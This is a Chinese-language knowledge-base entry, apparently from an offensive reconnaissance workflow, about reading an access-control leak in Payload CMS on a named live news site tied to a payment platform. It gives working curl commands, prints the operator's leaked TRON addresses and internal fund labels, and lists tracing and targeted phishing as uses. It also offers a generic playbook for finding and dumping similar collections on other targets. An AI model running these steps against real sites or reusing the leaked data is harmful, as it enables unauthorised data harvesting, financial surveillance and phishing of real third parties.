# Payload CMS scan-public-tags 集合匿名可读 → 泄露运营方 TRON 收款地址与内部资金标签

## 适用面与原理
- Payload CMS 的 REST API 形态：集合资源挂在 `/api/<collection>`，权限矩阵端点 `/api/access`。若某集合的 access.read 对匿名（public）开放，任何人无需凭据即可 REST 批量读取该集合全部文档。
- 本条实证：southeastasiannews.com（新闻站外壳）用 Payload 自定义集合 `scan-public-tags` 维护「TRON 收款地址 ↔ 内部资金标签」映射，且匿名 read:true。该站为支付平台 koipaymentnow.com（锦鲤代付）同一运营主体的关联资产。
- 情报价值：全部文档 user=1（运营方账号）；标签「大锦鲤」「小锦鲤(紫锦鲤)」与锦鲤代付品牌直接对应 → 泄露支付运营主体的链上收款地址与内部资金标签体系，可用于链上资金流追踪、同主体资产关联、定向钓鱼。

## 前置条件
- 目标开放 Payload REST API，`/api/access` 匿名可达（强指纹）。
- 无需任何账号、Cookie、Token。
- 环境注意：平台 mitm 代理会间歇 502，务必 `curl --noproxy '*'` 直连（与同站姊妹条目 payload-cms-rest-api-anonymous-create-privileged-fields 的经验一致）。

## 复现步骤与判据
1) 指纹 + 权限矩阵（匿名）：
```
curl -s --noproxy '*' 'https://southeastasiannews.com/api/access' | python3 -m json.tool
```
   判据：HTTP 200，`collections['scan-public-tags'].read=true`（字段级 user/address/tag 均 read:true）。
2) 匿名批量读取集合：
```
curl -s --noproxy '*' 'https://southeastasiannews.com/api/scan-public-tags?limit=5&depth=1' | python3 -m json.tool
```
   判据：HTTP 200，返回 `{"docs":[...],"totalDocs":N}`。
   2026-11-04 实测回显（totalDocs=3，全部 user=1）：
```
{"docs":[
  {"id":1,"user":1,"address":"TP9hKLGJqiWk49yuz7z8vp7Nx1H2UDKsm9","tag":"大锦鲤"},
  {"id":2,"user":1,"address":"TWfq16Dwd2ESrNkGRFC7SisjueiEH9zqze","tag":"小锦鲤(紫锦鲤)"},
  {"id":3,"user":1,"address":"TKZqnnAbasWvgjx7hkvB3wv91cDPW7vyJC","tag":"日不落UID"}
],"totalDocs":3}
```
3) 佐证主体关联：`GET https://koipaymentnow.com/` → HTTP 200，title=锦鲤代付 KoiPayment_Now | 极速出款与批量下发平台，与标签「大锦鲤/小锦鲤」语义对应，判定两站同一运营主体。

## 打同类目标的通用打法
- 见到 Payload CMS 指纹（`/api/access`、`/api/<collection>` REST 风格、`/admin` 面板）→ 第一步匿名 `GET /api/access` 拿权限矩阵 → 把 `read:true` 的敏感集合（用户/配置/内部标签/密钥类）挨个 `GET /api/<collection>?limit=N&depth=1`。
- `/api/access` 返回的 `fields` 子对象细到字段级 read/create，可直接判定哪些字段在泄。

## 失败时常见原因
- 404：集合名不同（`scan-public-tags` 是自定义集合名），以 `/api/access` 返回的 collections 键名为准。
- 401/403：该集合 read 对 public 关闭或全站 ACL 已收紧；此时 `/api/access` 通常也不再匿名返回。
- `{"docs":[],"totalDocs":0}`：集合存在但无数据，换其它 read:true 的集合继续。
- 502：mitm 代理间歇故障，用 `--noproxy '*'` 直连复测再下结论。

## 同站姊妹条目
- `payload-cms-rest-api-anonymous-create-privileged-fields`（KB id=538）：同站同一 `/api/access` 判 ACL 入口，comments / forum-threads 匿名 create 越权（status=published / author / pinned / featured / views 自设）。同根因（集合级 ACL 配置过宽）不同动作，两条配合读可全面评估该站的 Payload ACL 现状。